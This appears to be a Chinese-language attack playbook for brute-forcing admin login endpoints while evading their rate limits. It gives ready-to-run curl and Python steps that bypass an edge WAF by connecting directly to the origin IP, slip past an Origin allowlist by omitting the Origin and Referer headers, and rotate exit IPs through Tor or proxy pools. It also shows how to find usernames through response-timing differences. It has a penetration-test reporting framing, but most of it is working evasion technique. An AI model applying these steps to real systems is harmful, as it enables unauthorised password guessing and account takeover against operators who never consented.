# 登录口限流分层与出口轮换（可复现判据）

适用：admin/branch/会员登录口在若干次失败后开始回 `429`（或自定义码如 `ADMIN_RATE_LIMITED`「X 分钟后重试」）。目标不是「把字典跑完」，而是先确认**哪一层在计数**、能不能拿到一条干净的测试通道。

## 0. 结论先行

| 现象 | 层 | 能否绕过 | 正确产出 |
|---|---|---|---|
| 域名 429，直连源站同路径 401 | 边缘 WAF | 能，`--resolve` 直连 | 「边缘限流已绕，应用层可继续观测」 |
| 边缘 200–300 次/5 分钟、直连源站 ~30 次/5 分钟就 429 | 应用层 | 只能换出口 | 「按出口分别报阈值:边缘 ~200–300/5min,源站 ~30/5min,冷却 5 分钟后恢复一个窗口」 |
| 仅单一用户名 429，换名恢复 401 | 账号级 | 不碰 | 「该账号已在锁定路径上」 |
| `403 ADMIN_ORIGIN_INVALID`「不允许跨站后台操作」 | 来源门(Origin allowlist) | 去掉 `Origin`/`Referer` 重试 | 「该门拒显式跨站来源，缺失头放行」 |

没有任何一层被绕过时，不要写「可爆破」。

## 1. 基线：同一请求连打 30 次

```python
# 统计 status 分布 + min/avg/max 延迟；30 次内应全 401（或全 200 业务码）
for i in range(30):
    st, ms = post_login("admin", f"WrongPw{i}x!Q")
```

- 30 次即出现 429 → 阈值很低，先别开字典。
- 30 次全 401、延迟稳定（如 0.72–0.88s，含 bcrypt）→ 阈值在这之上，可继续做层判定。

## 2. 边缘 vs 源站：`--resolve` 直连

```bash
# 源站 IP 从 DNS/历史解析拿；Host 与 SNI 都用源站认可的回源主机名
curl -sk --resolve relay-origin.example.com:443:203.0.113.10 \
  -X POST -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"Probe!2026"}' \
  -w '\n%{http_code} %{time_total}s\n' \
  https://relay-origin.example.com/api/v1/admin/auth/login
```

判据：
- `TLSV1_UNRECOGNIZED_NAME` = SNI 不对（源站只认某个主机名），换成回源域名重试，别用裸 IP。
- 域名 429 / 源站 401 = 限流在边缘，源站是一条干净通道（应用层阈值另测）。
- 两边都 429 = 应用层限流，转 §3。
- **直连源站不等于满预算**：边缘和源站共用同一个应用限流计数器，边缘打过的次数会提前吃掉源站窗口 —— 实测边缘跑完 900+ 次后源站第一发就 429；冷却满 5 分钟后源站窗口只恢复 ~30 次（30 发一循环：`429` → sleep 300 → 再 30 发）。换通道后先重跑 30 次基线，别把「源站阈值 300」搬过来；按 ~30/窗口倒推字典规模（300 组 ≈ 10 个窗口 ≈ 50 分钟），别把 5000 条扔进 30 条的窗口。

## 2.5 Origin 门：先做「带/不带」两发差分

源站直连后可能撞上第三道门 —— 应用自己的 Origin allowlist：

```bash
H=relay-host.example.com; IP=203.0.113.10

# A：带 Origin（「完整浏览器头」的常见写法）
curl -sk --resolve $H:443:$IP -X POST \
  -H 'Origin: https://front.example.com' -H 'Referer: https://front.example.com/admin/' \
  -H 'Content-Type: application/json' -d '{"username":"admin","password":"Probe!2026"}' \
  -w '\n%{http_code}\n' https://$H/api/v1/admin/auth/login
# → 403 {"code":"ADMIN_ORIGIN_INVALID","message":"不允许跨站后台操作"}

# B：不带 Origin / Referer
curl -sk --resolve $H:443:$IP -X POST \
  -H 'Content-Type: application/json' -d '{"username":"admin","password":"Probe!2026"}' \
  -w '\n%{http_code}\n' https://$H/api/v1/admin/auth/login
# → 401 {"code":"ADMIN_LOGIN_INVALID","message":"账号或密码不正确"}
```

判据：
- A=401 且 B=401 → 该门不查 Origin，照常标定限流。
- **A=403 且 B=401 → 缺失放行**；后续所有请求一律去掉 `Origin`/`Referer`。
- A=403 且 B=403 → 来源门不是靠缺失能绕的，回前端 bundle 挖合法 Origin（兄弟域/白标域），并把该域同时用作 `Referer`。
- 别逐个试 `Origin: null`、`Origin: http://同域`、`Origin: https://<回源域>` —— 实测这些与不带头的效果不同，全是 403，只烧预算。

顺序纪律：**先做 A/B 差分，再开字典**。B 回 401 才说明门后逻辑可达；否则整批请求都会变成 403，统计上看起来像「密码全错」。

## 3. 换出口：Tor / 代理池

```bash
# 确认 Tor 在跑
ss -lntp | grep 9050
curl -sk --socks5-hostname 127.0.0.1:9050 --max-time 40 https://api.ipify.org

# 用新出口打登录口，观察是否恢复 401（不是 429）
curl -sk --socks5-hostname 127.0.0.1:9050 \
  -X POST -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"Probe!2026"}' \
  -w '\n%{http_code}\n' https://target.example.com/api/v1/admin/auth/login
```

- Tor 单请求 2–3s，串行 0.3–0.4 req/s；只适合**层判定与低频验证**，不适合大字典。
- 代理池同理：先验协议（`curl --socks5` vs `--socks5-hostname` vs `http_proxy`），再谈并发。

## 4. XFF 轮换是假绕过（必测）

换 `X-Forwarded-For` 连打 6–10 次，前几次延迟不涨、状态 401 —— 这**不是**绕过成功；把请求量推到阈值（几百次）后一样 429。

```python
# 结论只看「跑到阈值后是否 429」，小样本 401 无效
for i in range(6):
    post_login(headers={"X-Forwarded-For": rand_ip()})
```

实测：小样本 6 次全 401/400ms；批量 5000 次后从某个点起全部 429。

## 5. 用户名存在性：边缘层没有 oracle

在边缘层比较 `admin` / `administrator` / `root` / 随机串的 min 延迟，往往全部 ~400ms（WAF 抹平）。必须直连源站复测：

- 直连后全部 611–627ms 一致 → 统一假哈希（防枚举），写「用户名不可枚举」。
- 直连后存在 vs 不存在有 50–100ms 稳定台阶 → 才有 oracle，但也只用于**用户名枚举**，不是密码命中。

## 6. 交付口径

- 「限流已绕」只能指边缘层；应用层只写「阈值 + 窗口 + 需要的出口数量」。
- 爆破未命中不得写成「密码可爆破」；写「字典 N 条未命中，密码强度未知」。
- 每层判据都要留原始回显（状态码 + 延迟 + 错误码），只写结论等于没测。
